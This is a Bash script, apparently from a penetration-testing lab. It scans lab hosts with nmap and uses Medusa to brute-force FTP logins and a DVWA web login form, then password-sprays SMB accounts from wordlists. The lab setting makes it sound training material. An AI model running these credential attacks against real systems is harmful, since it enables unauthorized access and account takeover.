#!/usr/bin/env bash
set -euo pipefail

# Script de referencia para execucao dentro do container Kali Linux ou GitHub Codespaces
# Requer: medusa, nmap, smbclient, ftp, curl

WORDLIST_USERS="/opt/lab/wordlists/users.txt"
WORDLIST_PASS="/opt/lab/wordlists/passwords.txt"
WORDLIST_SPRAY="/opt/lab/wordlists/spray_passwords.txt"

echo "[1/4] Reconhecimento com Nmap na rede interna (172.28.0.0/24)"
nmap -sV -p 21,80,445 172.28.0.20-22

echo "[2/4] Forca bruta em FTP (172.28.0.21) com Medusa"
medusa -h 172.28.0.21 -U "$WORDLIST_USERS" -P "$WORDLIST_PASS" -M ftp -t 4 -f

echo "[3/4] Automacao de tentativas em formulario Web DVWA (172.28.0.20)"
medusa -h 172.28.0.20 -u admin -P "$WORDLIST_PASS" -M http \
  -m DIR:/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 2 -f

echo "[4/4] Password Spraying em SMB (172.28.0.22)"
while IFS= read -r spray_pass; do
  [ -z "$spray_pass" ] && continue
  echo " -> Testando senha unica '$spray_pass' contra lista de usuarios..."
  medusa -h 172.28.0.22 -U "$WORDLIST_USERS" -p "$spray_pass" -M smbnt -t 2
done < "$WORDLIST_SPRAY"
